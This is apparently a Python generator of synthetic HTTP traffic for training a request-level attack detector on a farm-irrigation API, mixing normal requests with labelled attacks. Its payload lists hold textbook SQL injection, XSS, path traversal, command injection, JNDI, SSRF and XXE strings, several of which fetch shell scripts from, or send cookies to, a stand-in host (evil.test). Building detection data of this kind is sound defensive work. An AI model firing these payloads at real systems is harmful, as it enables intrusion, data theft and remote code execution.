"""Synthetic HTTP traffic for the request detector: normal Qatra API calls + attack requests (SQLi, XSS, suspicious API use).

No public web-attack dataset is bundled, so the attack side is composed from standard textbook payload fragments, mutated (case, comments,
whitespace, URL / double encoding) and placed in query strings, JSON bodies and paths. The normal side includes hard negatives (apostrophes in
farm names, Arabic text, SQL words in notes). `seed` makes train and test sets independent; `family_split` holds payload families out entirely.
"""
import json
import random
from pathlib import Path
import urllib.parse

UUIDS = ["3f2a9c1e-5b7d-4e8a-9c3d-1a2b3c4d5e6f", "9b1d7e22-0c44-4f6a-8a11-5d6e7f809a1b", "c0ffee00-1234-4abc-8def-0123456789ab"]
AR_WORDS = ["طماطم", "بطاطا", "مزرعة النور", "المنطقة الشمالية", "ري صباحي", "حقل 3", "تحتاج مراقبة", "طرابلس", "بئر رقم 2", "الوجدي"]
EN_WORDS = ["Farmer's field", "O'Brien farm", "north plot", "select a crop", "drop-in visit", "union of farmers", "update later", "or maybe tomorrow", "test--1", "a=b"]


_ROUTES: list[tuple[str, str]] | None = None


def route_table() -> list[tuple[str, str]]:
    """(method, path template) of every REST route the real app exposes (`routes.json`, refreshed by `make dump-routes`). Normal traffic must cover all
    legitimate endpoints, otherwise a new endpoint (e.g. the security dashboard's) looks 'unusual' to the model and legitimate admins get flagged."""
    global _ROUTES
    if _ROUTES is None:
        _ROUTES = [tuple(r) for r in json.loads((Path(__file__).parent / "routes.json").read_text())]
    return _ROUTES


LEGIT_QUERIES = ["", "limit=25&offset=0", "role=super_admin", "role=admin&limit=100", "status=open", "severity=high", "q=" + "login", "success=false", "include_false_positives=true", "min_confidence=0.9",
                 "trust_status=pending", "label=sql_injection&detector=http_model", "purpose=ids_flow", "from=2026-06-01&to=2026-06-30&format=csv"]


def _from_routes(rng: random.Random):
    import re
    method, tpl = rng.choice(route_table())
    path = re.sub(r"\{[^}]*(id|ip)[^}]*\}", lambda m: rng.choice(UUIDS) if "ip" not in m.group(0) else "203.0.113." + str(rng.randint(1, 250)), tpl)
    path = re.sub(r"\{[^}]+\}", lambda m: rng.choice(["tomato", "potato", "1", "approve"]), path)
    query = rng.choice(LEGIT_QUERIES) or None if method == "GET" else None
    body = None if method in ("GET", "DELETE") else json.dumps(rng.choice([{}, {"name": rng.choice(AR_WORDS)}, {"confirm": True}, {"reason": "تحقيق في الحادثة"}, {"status": "investigating"}, {"values": {"lock_minutes": 30}}]))
    return method, path, query, body


def _normal(rng: random.Random) -> tuple[str, str, str | None, str | None]:
    u = rng.choice(UUIDS)
    kinds = [
        ("GET", "/api/v1/farms", None, None), ("GET", f"/api/v1/farms/{u}", None, None), ("GET", f"/api/v1/farms/{u}/zones", None, None),
        ("GET", f"/api/v1/zones/{u}/readings", f"from=2026-06-0{rng.randint(1, 9)}T00:00:00Z&interval={rng.choice(['raw', '5m', '1h', '1d'])}&kind=soil_moisture", None),
        ("GET", f"/api/v1/zones/{u}/latest", None, None), ("GET", f"/api/v1/zones/{u}/recommendation", None, None), ("GET", "/api/v1/notifications", f"unread_only={rng.choice(['true', 'false'])}&limit={rng.randint(5, 50)}", None),
        ("GET", f"/api/v1/farms/{u}/water-usage", f"period={rng.choice(['day', 'week', 'month'])}", None), ("GET", "/api/v1/admin/users", f"q={urllib.parse.quote(rng.choice(AR_WORDS + EN_WORDS))}&limit=20&offset=0", None),
        ("GET", "/api/v1/admin/irrigation-events", f"status={rng.choice(['completed', 'running', 'failed'])}&limit=25", None), ("GET", "/api/v1/crops", None, None),
        ("POST", "/api/v1/auth/login", None, json.dumps({"email": f"user{rng.randint(1, 99)}@example.com", "password": "[masked]"})),
        ("POST", "/api/v1/auth/refresh", None, json.dumps({})),
        ("POST", f"/api/v1/zones/{u}/irrigate", None, json.dumps({"duration_min": rng.randint(1, 60), "confirm": True})),
        ("PATCH", f"/api/v1/zones/{u}/mode", None, json.dumps({"mode": rng.choice(["auto", "manual", "off"])})),
        ("POST", "/api/v1/farms", None, json.dumps({"name": rng.choice(AR_WORDS + EN_WORDS), "location_text": rng.choice(AR_WORDS + EN_WORDS), "area_m2": rng.randint(100, 9000)})),
        ("POST", "/api/v1/admin/notifications/broadcast", None, json.dumps({"title_ar": rng.choice(AR_WORDS), "body_ar": " ".join(rng.sample(AR_WORDS, 3))})),
        ("PATCH", f"/api/v1/admin/zones/{u}", None, json.dumps({"name": rng.choice(AR_WORDS + EN_WORDS), "moisture_target": rng.randint(60, 100)})),
    ]
    if rng.random() < 0.55:
        return _from_routes(rng)
    return rng.choice(kinds)


SQLI = ["' OR '1'='1", "' OR 1=1--", "\" OR \"\"=\"", "') OR ('1'='1", "' UNION SELECT NULL,username,password FROM users--", "1 UNION ALL SELECT 1,2,3",
        "'; DROP TABLE users;--", "1; SELECT pg_sleep(5)--", "' AND (SELECT COUNT(*) FROM users)>0--", "admin'--", "1' AND SLEEP(5)#", "' OR EXISTS(SELECT * FROM users)--",
        "1 AND 1=CONVERT(int,(SELECT @@version))", "' ORDER BY 10--", "'; EXEC xp_cmdshell('dir');--", "1' OR '1'='1' /*", "x' AND substring(version(),1,1)='5", "\\' OR 1=1 LIMIT 1 -- -"]
XSS = ["<script>alert(1)</script>", "<img src=x onerror=alert(1)>", "\"><svg/onload=alert(document.domain)>", "<iframe src=javascript:alert(1)>", "javascript:alert(document.cookie)",
       "<body onload=alert(1)>", "<a href=\"javascript:fetch('//evil.test/'+document.cookie)\">x</a>", "'-alert(1)-'", "<details open ontoggle=alert(1)>", "<input autofocus onfocus=alert(1)>",
       "<svg><script>alert&#40;1&#41;</script>", "<script src=//evil.test/x.js></script>", "<marquee onstart=alert(1)>"]
SUSPICIOUS_PATHS = ["/api/v1/../../etc/passwd", "/api/v1/admin/../../../../windows/win.ini", "/.env", "/.git/config", "/wp-admin/setup-config.php", "/phpmyadmin/index.php", "/actuator/env",
                    "/api/v1/admin/users;cat+/etc/passwd", "/cgi-bin/../../bin/sh", "/api/v1/farms/%2e%2e%2f%2e%2e%2fetc%2fpasswd", "/server-status", "/api/v1/debug/vars", "/backup.sql", "/id_rsa"]
SUSPICIOUS_QUERY = ["cmd=cat /etc/passwd", "file=../../../etc/shadow", "exec=;wget http://evil.test/s.sh|sh", "q=$(curl evil.test|sh)", "page=php://filter/convert.base64-encode/resource=index",
                    "redirect=http://169.254.169.254/latest/meta-data/", "url=file:///etc/passwd", "name=`id`", "x=${jndi:ldap://evil.test/a}"]
SUSPICIOUS_BODY = ['{"role": "super_admin", "is_admin": true}', '{"__proto__": {"admin": true}}', '{"email": {"$ne": null}, "password": {"$ne": null}}', '{"id": "../../../etc/passwd"}',
                   '{"owner_id": "00000000-0000-0000-0000-000000000000", "role": "admin"}', '{"template": "{{7*7}}{{config}}"}', '{"xml": "<!DOCTYPE x [<!ENTITY y SYSTEM \\"file:///etc/passwd\\">]><x>&y;</x>"}']


def _mutate(rng: random.Random, s: str) -> str:
    if rng.random() < 0.35:
        s = "".join(c.upper() if rng.random() < 0.4 else c for c in s)
    if rng.random() < 0.25:
        s = s.replace(" ", rng.choice(["/**/", "+", "%09", "  "]))
    return s


def _wrap(rng: random.Random, payload: str, base: tuple) -> tuple[str, str, str | None, str | None]:
    method, path, query, body = base
    payload = _mutate(rng, payload)
    where = rng.choice(["query", "body", "path"]) if method != "GET" else rng.choice(["query", "query", "path"])
    if where == "query" or (where == "body" and body is None):
        enc = rng.choice([payload, urllib.parse.quote(payload), urllib.parse.quote(urllib.parse.quote(payload))])
        key = rng.choice(["q", "id", "name", "search", "farm", "status", "from"])
        query = f"{query + '&' if query else ''}{key}={enc}"
    elif where == "body":
        field = rng.choice(["name", "email", "note", "location_text", "title_ar", "q"])
        body = json.dumps({field: payload}, ensure_ascii=False)
    else:
        path = path + "/" + urllib.parse.quote(payload, safe="")
    return method, path, query, body


def generate(n: int, seed: int, family_split: str | None = None) -> list[tuple[tuple, str]]:
    """Returns [((method, path, query, body), label)]. family_split='train'|'test' partitions the payload fragments (held-out families)."""
    rng = random.Random(seed)

    def pick(pool: list[str]) -> str:
        if family_split is None:
            return rng.choice(pool)
        half = [p for i, p in enumerate(pool) if (i % 2 == 0) == (family_split == "train")]
        return rng.choice(half)

    out = []
    for _ in range(n):
        r = rng.random()
        base = _normal(rng)
        if r < 0.50:
            out.append((base, "normal"))
        elif r < 0.70:
            out.append((_wrap(rng, pick(SQLI), base), "sql_injection"))
        elif r < 0.85:
            out.append((_wrap(rng, pick(XSS), base), "xss"))
        else:
            k = rng.random()
            if k < 0.4:
                out.append((("GET", pick(SUSPICIOUS_PATHS), None, None), "suspicious_api"))
            elif k < 0.7:
                out.append(((base[0], base[1], pick(SUSPICIOUS_QUERY), base[3]), "suspicious_api"))
            else:
                out.append((("POST", base[1], base[2], pick(SUSPICIOUS_BODY)), "suspicious_api"))
    return out
